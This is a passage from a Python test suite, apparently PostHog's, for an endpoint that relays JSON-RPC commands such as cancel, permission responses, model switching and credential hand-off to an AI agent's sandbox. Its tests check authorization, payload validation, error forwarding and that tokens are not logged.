        self.assertEqual(response.status_code, status.HTTP_200_OK)
        response = self.client.patch(url, {"state": {key: "review_hog"}}, format="json")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        run.refresh_from_db()
        assert run.state[key] == original

    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_refuses_a_model_outside_the_runs_gateway_pin(self, mock_post):
        reset_sandbox_jwt_key_cache()
        task = self.create_task()
        run = self._create_run_with_sandbox(task)
        TaskRun.objects.filter(id=run.id).update(state={**(run.state or {}), "ai_gateway_product": "slack_app"})

        response = self.client.post(
            self._command_url(task, run),
            {
                "jsonrpc": "2.0",
                "method": "set_config_option",
                "params": {"configId": "model", "value": "zai-org/glm-5.3"},
                "id": "req-pin",
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        mock_post.assert_not_called()

    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_proxies_a_model_inside_the_runs_gateway_pin(self, mock_post):
        reset_sandbox_jwt_key_cache()
        self._mock_agent_response(mock_post, {"jsonrpc": "2.0", "id": "req-pin", "result": {"updated": True}})
        task = self.create_task()
        run = self._create_run_with_sandbox(task)
        TaskRun.objects.filter(id=run.id).update(state={**(run.state or {}), "ai_gateway_product": "slack_app"})

        response = self.client.post(
            self._command_url(task, run),
            {
                "jsonrpc": "2.0",
                "method": "set_config_option",
                "params": {"configId": "model", "value": "claude-opus-5"},
                "id": "req-pin",
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(mock_post.call_args[1]["json"]["params"]["value"], "claude-opus-5")

    @parameterized.expand(
        [
            ("with_the_flag", True, status.HTTP_200_OK),
            ("without_the_flag", False, status.HTTP_400_BAD_REQUEST),
        ]
    )
    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY, DEBUG=False)
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    @patch("products.tasks.backend.feature_flags.posthoganalytics.feature_enabled")
    @patch("products.tasks.backend.feature_flags.get_required_model_flag", return_value=GATED_MODEL_FLAG)
    def test_command_switches_to_a_gated_model_only_with_its_flag(
        self, _name, flag_enabled, expected_status, _mock_required_flag, mock_feature_enabled, mock_post
    ):
        reset_sandbox_jwt_key_cache()
        mock_feature_enabled.return_value = flag_enabled
        self._mock_agent_response(mock_post, {"jsonrpc": "2.0", "id": "req-gated", "result": {"updated": True}})
        task = self.create_task()
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            {
                "jsonrpc": "2.0",
                "method": "set_config_option",
                "params": {"configId": "model", "value": "moonshotai/kimi-k3"},
                "id": "req-gated",
            },
            format="json",
        )

        self.assertEqual(response.status_code, expected_status)
        self.assertEqual(mock_post.called, flag_enabled)

    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_proxies_mcp_response_with_payload(self, mock_post):
        reset_sandbox_jwt_key_cache()
        self._mock_agent_response(
            mock_post,
            {"jsonrpc": "2.0", "id": "req-6", "result": {"acknowledged": True}},
        )

        task = self.create_task()
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            {
                "jsonrpc": "2.0",
                "method": "mcp_response",
                "params": {
                    "requestId": "relay-1",
                    "server": "playwright",
                    "payload": {"jsonrpc": "2.0", "id": 1, "result": {"content": []}},
                },
                "id": "req-6",
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        call_kwargs = mock_post.call_args[1]
        self.assertEqual(call_kwargs["json"]["method"], "mcp_response")
        self.assertEqual(call_kwargs["json"]["params"]["requestId"], "relay-1")
        self.assertEqual(call_kwargs["json"]["params"]["server"], "playwright")
        # The relayed JSON-RPC response is forwarded to the sandbox verbatim.
        self.assertEqual(
            call_kwargs["json"]["params"]["payload"], {"jsonrpc": "2.0", "id": 1, "result": {"content": []}}
        )

    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_proxies_mcp_response_with_error(self, mock_post):
        reset_sandbox_jwt_key_cache()
        self._mock_agent_response(
            mock_post,
            {"jsonrpc": "2.0", "id": "req-7", "result": {"acknowledged": True}},
        )

        task = self.create_task()
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            {
                "jsonrpc": "2.0",
                "method": "mcp_response",
                "params": {
                    "requestId": "relay-2",
                    "server": "playwright",
                    "error": {"code": -32001, "message": "server process exited"},
                },
                "id": "req-7",
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        call_kwargs = mock_post.call_args[1]
        self.assertEqual(call_kwargs["json"]["method"], "mcp_response")
        self.assertEqual(call_kwargs["json"]["params"]["error"], {"code": -32001, "message": "server process exited"})

    @parameterized.expand([(True,), (False,)])
    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_proxies_credential_response_and_never_persists_the_token(self, owner_matches, mock_post):
        reset_sandbox_jwt_key_cache()
        token = "sk-ant-oat01-fake-test-token-0000000000000000"
        self._mock_agent_response(
            mock_post,
            {"jsonrpc": "2.0", "id": "req-8", "result": {"acknowledged": True}},
        )

        task = self.create_task()
        run = self._create_run_with_sandbox(task)
        run.state["claude_subscription_user_id"] = self.user.id if owner_matches else self.user.id + 1
        run.save(update_fields=["state"])
        state_before = dict(run.state or {})

        with self.assertLogs(level="DEBUG") as captured:
            response = self.client.post(
                self._command_url(task, run),
                {
                    "jsonrpc": "2.0",
                    "method": "credential_response",
                    "params": {
                        "requestId": "cred-1",
                        "credential": "claude_subscription_token",
                        "token": token,
                    },
                    "id": "req-8",
                },
                format="json",
            )

        if not owner_matches:
            assert response.status_code == status.HTTP_403_FORBIDDEN
            mock_post.assert_not_called()
            return
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        call_kwargs = mock_post.call_args[1]
        assert call_kwargs["allow_redirects"] is False
        assert call_kwargs["timeout"] == 5
        self.assertEqual(call_kwargs["json"]["method"], "credential_response")
        self.assertEqual(call_kwargs["json"]["params"]["token"], token)
        run.refresh_from_db()
        self.assertEqual(run.state, state_before)
        for record in captured.records:
            self.assertNotIn(token, record.getMessage())

    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    def test_command_rejects_credential_response_with_token_and_error(self):
        task = self.create_task()
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            {
                "jsonrpc": "2.0",
                "method": "credential_response",
                "params": {
                    "requestId": "cred-2",
                    "credential": "claude_subscription_token",
                    "token": "sk-ant-oat01-fake-test-token-0000000000000000",
                    "error": "no_token",
                },
                "id": "req-9",
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)

    def _create_posthog_ai_task(self, created_by: User | None = None):
        return Task.objects.create(
            team=self.team,
            created_by=created_by or self.user,
            title="Max session",
            description="Max session",
            origin_product=Task.OriginProduct.POSTHOG_AI,
        )

    def _capture_calls_for_event(self, mock_capture, event):
        return [call for call in mock_capture.call_args_list if call.kwargs.get("event") == event]

    @parameterized.expand(
        [
            ("accepted", {"result": {"resolved": True}}, True),
            (
                "rpc_error",
                {"error": {"code": -32000, "message": "No pending permission request found for id: perm-1"}},
                False,
            ),
            ("unconfirmed", {"result": {"acknowledged": True}}, False),
            ("false", {"result": {"resolved": False}}, False),
        ]
    )
    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.models.posthoganalytics.capture")
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_emits_permission_responded_telemetry_for_posthog_ai(
        self, _name, envelope, expected_success, mock_post, mock_capture
    ):
        reset_sandbox_jwt_key_cache()
        payload = {"jsonrpc": "2.0", "id": "req-4", **envelope}
        self._mock_agent_response(mock_post, payload)
        task = self._create_posthog_ai_task()
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            {
                "jsonrpc": "2.0",
                "method": "permission_response",
                "params": {"requestId": "perm-1", "optionId": "allow"},
                "id": "req-4",
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        calls = self._capture_calls_for_event(mock_capture, "permission_responded")
        self.assertEqual(len(calls), 1)
        props = calls[0].kwargs["properties"]
        self.assertEqual(props["origin_product"], Task.OriginProduct.POSTHOG_AI)
        self.assertEqual(props["run_id"], str(run.id))
        self.assertEqual(props["request_id"], "perm-1")
        self.assertEqual(props["option_id"], "allow")
        self.assertEqual(props["success"], expected_success)
        self.assertEqual(response.json(), payload)
        self.assertEqual(props["surface"], "relay")
        self.assertIsNone(props["conversation_id"])

    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.models.posthoganalytics.capture")
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_emits_task_run_cancelled_telemetry_for_posthog_ai(self, mock_post, mock_capture):
        reset_sandbox_jwt_key_cache()
        self._mock_agent_response(mock_post, {"jsonrpc": "2.0", "id": "req-2", "result": {"cancelled": True}})
        task = self._create_posthog_ai_task()
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            {"jsonrpc": "2.0", "method": "cancel", "id": "req-2"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        calls = self._capture_calls_for_event(mock_capture, "task_run_cancelled")
        self.assertEqual(len(calls), 1)
        props = calls[0].kwargs["properties"]
        self.assertEqual(props["origin_product"], Task.OriginProduct.POSTHOG_AI)
        self.assertEqual(props["cancel_source"], "user")
        self.assertEqual(props["surface"], "relay")
        self.assertIsNone(props["conversation_id"])

    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.models.posthoganalytics.capture")
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_no_control_verb_telemetry_for_non_posthog_ai(self, mock_post, mock_capture):
        reset_sandbox_jwt_key_cache()
        self._mock_agent_response(mock_post, {"jsonrpc": "2.0", "id": "req-2", "result": {"cancelled": True}})
        # USER_CREATED task (e.g. PostHog Desktop) — the generic relay must not emit PostHog AI funnels.
        task = self.create_task()
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            {"jsonrpc": "2.0", "method": "cancel", "id": "req-2"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(self._capture_calls_for_event(mock_capture, "task_run_cancelled"), [])
        self.assertEqual(self._capture_calls_for_event(mock_capture, "permission_responded"), [])

    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.models.posthoganalytics.capture")
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_permission_telemetry_marks_forward_failure(self, mock_post, mock_capture):
        reset_sandbox_jwt_key_cache()
        self._mock_agent_response(mock_post, {"error": "agent rejected"}, status_code=502)
        task = self._create_posthog_ai_task()
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            {
                "jsonrpc": "2.0",
                "method": "permission_response",
                "params": {"requestId": "perm-1", "optionId": "allow"},
                "id": "req-4",
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_502_BAD_GATEWAY)
        calls = self._capture_calls_for_event(mock_capture, "permission_responded")
        self.assertEqual(len(calls), 1)
        self.assertFalse(calls[0].kwargs["properties"]["success"])

    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.models.posthoganalytics.capture")
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_cancel_failure_emits_no_telemetry(self, mock_post, mock_capture):
        # The conversation layer recorded a cancel only when it actually reached the agent;
        # the relay mirrors that — a failed forward records nothing.
        reset_sandbox_jwt_key_cache()
        self._mock_agent_response(mock_post, {"error": "agent rejected"}, status_code=502)
        task = self._create_posthog_ai_task()
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            {"jsonrpc": "2.0", "method": "cancel", "id": "req-2"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_502_BAD_GATEWAY)
        self.assertEqual(self._capture_calls_for_event(mock_capture, "task_run_cancelled"), [])

    def test_command_denied_for_other_users_posthog_ai_run(self):
        # Auth equivalence for the relay cutover: a same-team user who did not create the PostHog AI
        # task cannot command its run (404 via task_visibility_q), matching the conversation layer's
        # `conversation.user == request.user` check. Removing the conversation-layer check is safe.
        other_user = self.create_organization_user("victim")
        task = self._create_posthog_ai_task(created_by=other_user)
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            {"jsonrpc": "2.0", "method": "cancel", "id": "req-2"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    def test_command_fails_without_sandbox_url(self):
        task = self.create_task()
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
            state={},
        )

        response = self.client.post(
            self._command_url(task, run),
            self._make_cancel(),
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_503_SERVICE_UNAVAILABLE)
        self.assertEqual(response.headers.get("Retry-After"), "2")
        self.assertEqual(
            response.json(),
            {
                "type": "runtime_unavailable",
                "code": "sandbox_not_ready",
                "error": "No active sandbox for this task run",
            },
        )

    @parameterized.expand(
        [
            ("completed", TaskRun.Status.COMPLETED),
            ("failed", TaskRun.Status.FAILED),
            ("cancelled", TaskRun.Status.CANCELLED),
        ]
    )
    def test_command_on_ended_run_without_sandbox_is_final(self, _name, run_status):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=run_status, state={})

        response = self.client.post(self._command_url(task, run), self._make_cancel(), format="json")

        self.assertEqual(response.status_code, status.HTTP_409_CONFLICT)
        self.assertIsNone(response.headers.get("Retry-After"))
        self.assertEqual(
            response.json(),
            {"code": "run_ended", "error": "This task run has ended and its sandbox is gone"},
        )

    @parameterized.expand(
        [
            ("cancel", {"jsonrpc": "2.0", "method": "cancel", "id": "req-1"}, status.HTTP_400_BAD_REQUEST),
            (
                "credential_response",
                {
                    "jsonrpc": "2.0",
                    "method": "credential_response",
                    "params": {"requestId": "cred-1", "credential": "claude_subscription_token", "error": "no_token"},
                    "id": "req-1",
                },
                status.HTTP_503_SERVICE_UNAVAILABLE,
            ),
        ]
    )
    def test_command_without_sandbox_for_desktop_grant(self, _name, body, expected_status):
        task = self.create_task()
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
            state={"claude_subscription_user_id": self.user.id},
        )

        client = self._oauth_client(ARRAY_APP_CLIENT_ID_DEV)
        response = client.post(self._command_url(task, run), body, format="json")

        self.assertEqual(response.status_code, expected_status)
        self.assertEqual(
            response.json(),
            {
                "type": "runtime_unavailable",
                "code": "sandbox_not_ready",
                "error": "No active sandbox for this task run",
            },
        )

    @parameterized.expand(
        [
            ("missing_jsonrpc", {"method": "user_message", "params": {"content": "hi"}}),
            ("invalid_jsonrpc", {"jsonrpc": "1.0", "method": "user_message", "params": {"content": "hi"}}),
            ("unknown_method", {"jsonrpc": "2.0", "method": "unknown_method", "params": {}}),
            ("user_message_empty_content", {"jsonrpc": "2.0", "method": "user_message", "params": {"content": ""}}),
            ("user_message_missing_content", {"jsonrpc": "2.0", "method": "user_message", "params": {}}),
            (
                "permission_response_missing_requestId",
                {"jsonrpc": "2.0", "method": "permission_response", "params": {"optionId": "allow"}},
            ),
            (
                "permission_response_missing_optionId",
                {"jsonrpc": "2.0", "method": "permission_response", "params": {"requestId": "req-1"}},
            ),
            (
                "permission_response_empty_params",
                {"jsonrpc": "2.0", "method": "permission_response", "params": {}},
            ),
            (
                "set_config_option_missing_configId",
                {"jsonrpc": "2.0", "method": "set_config_option", "params": {"value": "plan"}},
            ),
            (
                "set_config_option_missing_value",
                {"jsonrpc": "2.0", "method": "set_config_option", "params": {"configId": "mode"}},
            ),
            (
                "set_config_option_empty_params",
                {"jsonrpc": "2.0", "method": "set_config_option", "params": {}},
            ),
            (
                "mcp_response_missing_requestId",
                {
                    "jsonrpc": "2.0",
                    "method": "mcp_response",
                    "params": {"server": "playwright", "payload": {"result": {}}},
                },
            ),
            (
                "mcp_response_missing_server",
                {
                    "jsonrpc": "2.0",
                    "method": "mcp_response",
                    "params": {"requestId": "relay-1", "payload": {"result": {}}},
                },
            ),
            (
                "mcp_response_missing_payload_and_error",
                {
                    "jsonrpc": "2.0",
                    "method": "mcp_response",
                    "params": {"requestId": "relay-1", "server": "playwright"},
                },
            ),
            (
                "mcp_response_both_payload_and_error",
                {
                    "jsonrpc": "2.0",
                    "method": "mcp_response",
                    "params": {
                        "requestId": "relay-1",
                        "server": "playwright",
                        "payload": {"result": {}},
                        "error": {"code": -32001, "message": "boom"},
                    },
                },
            ),
            (
                "mcp_response_non_object_payload",
                {
                    "jsonrpc": "2.0",
                    "method": "mcp_response",
                    "params": {"requestId": "relay-1", "server": "playwright", "payload": "not-an-object"},
                },
            ),
            (
                "mcp_response_malformed_error",
                {
                    "jsonrpc": "2.0",
                    "method": "mcp_response",
                    "params": {
                        "requestId": "relay-1",
                        "server": "playwright",
                        "error": {"code": "not-an-int", "message": "boom"},
                    },
                },
            ),
            (
                # bool is an int subclass — the isinstance(code, bool) guard must still reject it.
                "mcp_response_bool_error_code",
                {
                    "jsonrpc": "2.0",
                    "method": "mcp_response",
                    "params": {
                        "requestId": "relay-1",
                        "server": "playwright",
                        "error": {"code": True, "message": "boom"},
                    },
                },
            ),
            (
                "mcp_response_oversized_params",
                {
                    "jsonrpc": "2.0",
                    "method": "mcp_response",
                    "params": {
                        "requestId": "relay-1",
                        "server": "playwright",
                        "payload": {"result": "x" * 300_001},
                    },
                },
            ),
            (
                "side_question_blank_question",
                {"jsonrpc": "2.0", "method": "side_question", "params": {"question": "   "}},
            ),
            (
                "side_question_empty_question",
                {"jsonrpc": "2.0", "method": "side_question", "params": {"question": ""}},
            ),
            (
                "side_question_missing_question",
                {"jsonrpc": "2.0", "method": "side_question", "params": {}},
            ),
            (
                "side_question_oversized_question",
                {"jsonrpc": "2.0", "method": "side_question", "params": {"question": "x" * 10_001}},
            ),
        ]
    )
    def test_command_rejects_invalid_payloads(self, _name, payload):
        task = self.create_task()
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            payload,
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)

    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_passes_modal_connect_token_as_query_param(self, mock_post):
        reset_sandbox_jwt_key_cache()
        self._mock_agent_response(mock_post, {"jsonrpc": "2.0", "result": {}})

        task = self.create_task()
        run = self._create_run_with_sandbox(
            task,
            sandbox_url="https://sandbox.modal.run",
            connect_token="modal-token-abc123",
        )

        response = self.client.post(
            self._command_url(task, run),
            self._make_cancel(),
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        call_kwargs = mock_post.call_args[1]
        self.assertEqual(call_kwargs["params"]["_modal_connect_token"], "modal-token-abc123")
        self.assertNotIn("_modal_connect_token", call_kwargs["headers"])

    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_no_query_params_for_docker(self, mock_post):
        reset_sandbox_jwt_key_cache()
        self._mock_agent_response(mock_post, {"jsonrpc": "2.0", "result": {}})

        task = self.create_task()
        run = self._create_run_with_sandbox(task, sandbox_url="http://localhost:47821")

        response = self.client.post(
            self._command_url(task, run),
            self._make_cancel(),
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        call_kwargs = mock_post.call_args[1]
        self.assertEqual(call_kwargs["params"], {})

    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_returns_502_on_connection_error(self, mock_post):
        reset_sandbox_jwt_key_cache()
        mock_post.side_effect = __import__("requests").ConnectionError("Connection refused")

        task = self.create_task()
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            self._make_cancel(),
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_502_BAD_GATEWAY)
        self.assertIn("not reachable", response.json()["error"])

    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_returns_504_on_timeout(self, mock_post):
        reset_sandbox_jwt_key_cache()
        mock_post.side_effect = __import__("requests").Timeout("Request timed out")

        task = self.create_task()
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            self._make_cancel(),
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_504_GATEWAY_TIMEOUT)
        self.assertIn("timed out", response.json()["error"])

    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_forwards_agent_server_auth_error(self, mock_post):
        reset_sandbox_jwt_key_cache()
        self._mock_agent_response(
            mock_post,
            {"error": "Missing authorization header"},
            status_code=401,
        )

        task = self.create_task()
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            self._make_cancel(),
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_502_BAD_GATEWAY)
        self.assertIn("Missing authorization header", response.json()["error"])

    @parameterized.expand(
        [
            ("cancel", 400, "No active session for this run", TaskRun.Status.IN_PROGRESS, 502, None),
            (
                "permission_response",
                400,
                "No active session for this run",
                TaskRun.Status.IN_PROGRESS,
                503,
                "agent_session_not_ready",
            ),
            ("permission_response", 404, "No active session for this run", TaskRun.Status.IN_PROGRESS, 502, None),
            ("permission_response", 400, "Invalid command", TaskRun.Status.IN_PROGRESS, 502, None),
            (
                "permission_response",
                400,
                "No active session for this run",
                TaskRun.Status.COMPLETED,
                409,
                "permission_target_ended",
            ),
            (
                "permission_response",
                400,
                "No active session for this run",
                TaskRun.Status.FAILED,
                409,
                "permission_target_ended",
            ),
            (
                "permission_response",
                400,
                "No active session for this run",
                TaskRun.Status.CANCELLED,
                409,
                "permission_target_ended",
            ),
        ]
    )
    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_forwards_agent_server_no_session_error(
        self, method, upstream_status, error, run_status, expected_status, code, mock_post
    ):
        reset_sandbox_jwt_key_cache()
        self._mock_agent_response(
            mock_post,
            {"error": error},
            status_code=upstream_status,
        )

        task = self.create_task()
        run = self._create_run_with_sandbox(task)
        run.status = run_status
        run.save(update_fields=["status"])

        response = self.client.post(
            self._command_url(task, run),
            {"jsonrpc": "2.0", "method": method, "params": {"requestId": "perm-1", "optionId": "allow"}}
            if method == "permission_response"
            else self._make_cancel(),
            format="json",
        )

        self.assertEqual(response.status_code, expected_status)
        self.assertEqual(response.json().get("code"), code)
        if run.is_terminal:
            mock_post.assert_not_called()
        elif expected_status == 503:
            self._mock_agent_response(mock_post, {"jsonrpc": "2.0", "result": {"resolved": True}})
            retry = self.client.post(
                self._command_url(task, run),
                {"jsonrpc": "2.0", "method": method, "params": {"requestId": "perm-1", "optionId": "allow"}},
                format="json",
            )
            self.assertEqual(retry.status_code, 200)
            self.assertEqual(mock_post.call_count, 2)
            self.assertEqual(mock_post.call_args_list[0].args, mock_post.call_args_list[1].args)
            self.assertEqual(mock_post.call_args_list[0].kwargs["json"], mock_post.call_args_list[1].kwargs["json"])

    @parameterized.expand(
        [
            ("rejected", 400, {"error": "No active session for this run"}),
            ("accepted", 200, {"jsonrpc": "2.0", "result": {"resolved": True}}),
        ]
    )
    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.models.posthoganalytics.capture")
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_permission_target_ends_during_delivery(self, _name, upstream_status, body, mock_post, mock_capture):
        reset_sandbox_jwt_key_cache()
        task = self._create_posthog_ai_task()
        run = self._create_run_with_sandbox(task)
        self._mock_agent_response(mock_post, body, status_code=upstream_status)

        def end_run(*args, **kwargs):
            TaskRun.objects.filter(id=run.id).update(status=TaskRun.Status.CANCELLED)
            return mock_post.return_value

        mock_post.side_effect = end_run
        response = self.client.post(
            self._command_url(task, run),
            {"jsonrpc": "2.0", "method": "permission_response", "params": {"requestId": "perm-1", "optionId": "allow"}},
            format="json",
        )
        self.assertEqual(response.status_code, 409)
        self.assertEqual(response.json()["code"], "permission_target_ended")
        self.assertEqual(mock_post.call_count, 1)
        calls = self._capture_calls_for_event(mock_capture, "permission_responded")
        self.assertFalse(calls[0].kwargs["properties"]["success"])

    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_sends_jwt_with_correct_claims(self, mock_post):
        reset_sandbox_jwt_key_cache()
        self._mock_agent_response(mock_post, {"jsonrpc": "2.0", "result": {}})

        task = self.create_task()
        run = self._create_run_with_sandbox(task)

        self.client.post(
            self._command_url(task, run),
            self._make_cancel(),
            format="json",
        )

        call_kwargs = mock_post.call_args[1]
        auth_header = call_kwargs["headers"]["Authorization"]
        token = auth_header.replace("Bearer ", "")

        public_key = get_sandbox_jwt_public_key()
        decoded = jwt.decode(
            token,
            public_key,
            audience="posthog:sandbox_connection",
            algorithms=["RS256"],
        )

        self.assertEqual(decoded["run_id"], str(run.id))
        self.assertEqual(decoded["task_id"], str(task.id))
        self.assertEqual(decoded["team_id"], self.team.id)
        self.assertEqual(decoded["user_id"], self.user.id)

    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_posts_to_correct_url(self, mock_post):
        reset_sandbox_jwt_key_cache()
        self._mock_agent_response(mock_post, {"jsonrpc": "2.0", "result": {}})

        task = self.create_task()
        run = self._create_run_with_sandbox(task, sandbox_url="http://localhost:47821")

        self.client.post(
            self._command_url(task, run),
            self._make_cancel(),
            format="json",
        )

        call_args = mock_post.call_args
        self.assertEqual(call_args[0][0], "http://localhost:47821/command")

    def test_command_cannot_access_other_team_run(self):
        other_org = Organization.objects.create(name="Other Org")
        other_team = Team.objects.create(organization=other_org, name="Other Team")
        other_task = Task.objects.create(
            team=other_team,
            title="Other Task",
            description="Description",
            origin_product=Task.OriginProduct.USER_CREATED,
        )
        other_run = TaskRun.objects.create(
            task=other_task,
            team=other_team,
            status=TaskRun.Status.IN_PROGRESS,
            state={"sandbox_url": "http://localhost:9999"},
        )

        response = self.client.post(
            self._command_url(other_task, other_run),
            self._make_user_message(),
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    def test_command_rejects_posthog_prefixed_methods(self):
        task = self.create_task()
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            {
                "jsonrpc": "2.0",
                "method": "_posthog/user_message",
                "params": {"content": "Hello via posthog prefix"},
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)

    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_with_trailing_slash_sandbox_url(self, mock_post):
        reset_sandbox_jwt_key_cache()
        self._mock_agent_response(mock_post, {"jsonrpc": "2.0", "result": {}})

        task = self.create_task()
        run = self._create_run_with_sandbox(task, sandbox_url="http://localhost:47821/")

        self.client.post(
            self._command_url(task, run),
            self._make_cancel(),
            format="json",
        )

        call_args = mock_post.call_args
        self.assertEqual(call_args[0][0], "http://localhost:47821/command")

    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_accepts_numeric_id(self, mock_post):
        reset_sandbox_jwt_key_cache()
        self._mock_agent_response(mock_post, {"jsonrpc": "2.0", "id": 42, "result": {}})

        task = self.create_task()
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            {"jsonrpc": "2.0", "method": "cancel", "id": 42},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        call_kwargs = mock_post.call_args[1]
        self.assertEqual(call_kwargs["json"]["id"], 42)

    @parameterized.expand([("cancel", 600), ("permission_response", 600)])
    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_uses_command_timeout(self, method, timeout, mock_post):
        reset_sandbox_jwt_key_cache()
        self._mock_agent_response(mock_post, {"jsonrpc": "2.0", "result": {}})

        task = self.create_task()
        run = self._create_run_with_sandbox(task)

        self.client.post(
